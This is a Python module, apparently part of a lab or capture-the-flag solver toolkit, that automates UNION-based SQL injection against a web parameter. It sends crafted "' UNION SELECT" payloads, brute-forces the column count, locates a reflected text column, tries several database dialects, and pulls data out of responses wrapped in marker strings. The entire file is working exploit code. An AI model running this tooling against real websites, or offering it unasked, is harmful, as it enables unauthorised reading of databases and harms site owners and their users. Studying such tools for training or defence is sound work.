from __future__ import annotations

import argparse
import re
import sys
from typing import Callable, Iterator

from ..client import Target, base_parser
from .dialects import BY_NAME, CANDIDATES, Dialect

MARKER = "qZvq9"
PROBE = "colok"
SEP = "~|~"
MAX_COLUMNS = 10

_PAIR = re.compile(re.escape(MARKER) + "(.*?)" + re.escape(MARKER), re.S)


def arg_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/filter")
    ap.add_argument("--param", default="category")
    ap.add_argument("--dialect", choices=sorted(BY_NAME))
    return ap


def tag(dialect: Dialect, expr: str) -> str:
    return dialect.concat(f"'{MARKER}'", expr, f"'{MARKER}'")


def clean(text: str) -> list[str]:
    return [c.strip() for c in _PAIR.findall(text) if "'" not in c and "&" not in c]


def ranked(names: list[str], needle: str) -> list[str]:
    hits = [n for n in names if needle in n.lower()]
    hits.sort(key=lambda n: (not n.lower().startswith(needle), len(n)))
    return hits


def send(target: Target, dialect: Dialect, path: str, param: str, cols: list[str], tail: str = ""):
    payload = f"' UNION SELECT {','.join(cols)}{tail}{dialect.comment}"
    return target.get(path, params={param: payload})


class Union:
    def __init__(self, target: Target, dialect: Dialect, path: str, param: str, ncols: int, col: int):
        self.target = target
        self.dialect = dialect
        self.path = path
        self.param = param
        self.ncols = ncols
        self.col = col

    def rows(self, expr: str, src: str | None = None, where: str = "") -> list[str]:
        cols = ["NULL"] * self.ncols
        cols[self.col] = tag(self.dialect, expr)
        tail = f" FROM {src}{where}" if src else self.dialect.from_dual
        return clean(send(self.target, self.dialect, self.path, self.param, cols, tail).text)

    def value(self, expr: str, src: str | None = None, where: str = "") -> str | None:
        got = self.rows(expr, src, where)
        return got[0] if got else None


def fit(target: Target, dialect: Dialect, path: str, param: str) -> Union | None:
    ncols = None
    for n in range(1, MAX_COLUMNS + 1):
        if send(target, dialect, path, param, ["NULL"] * n, dialect.from_dual).status_code == 200:
            ncols = n
            break
    if ncols is None:
        return None
    for i in range(ncols):
        cols = ["NULL"] * ncols
        cols[i] = tag(dialect, f"'{PROBE}'")
        if PROBE in clean(send(target, dialect, path, param, cols, dialect.from_dual).text):
            return Union(target, dialect, path, param, ncols, i)
    return None


def fitted(target: Target, path: str, param: str, name: str | None) -> Iterator[Union]:
    candidates = [BY_NAME[name]] if name else CANDIDATES
    for dialect in candidates:
        u = fit(target, dialect, path, param)
        if u is not None:
            yield u


def report(u: Union) -> None:
    print("dialect:", u.dialect.name)
    print("columns:", u.ncols, "text column:", u.col + 1)


def solve(args: argparse.Namespace, work: Callable[[Union], bool]) -> None:
    with Target.from_url(args.url, session=args.session) as target:
        for u in fitted(target, args.path, args.param, args.dialect):
            if work(u):
                return
    sys.exit("no dialect produced a working UNION; check injection point / --path / --param")
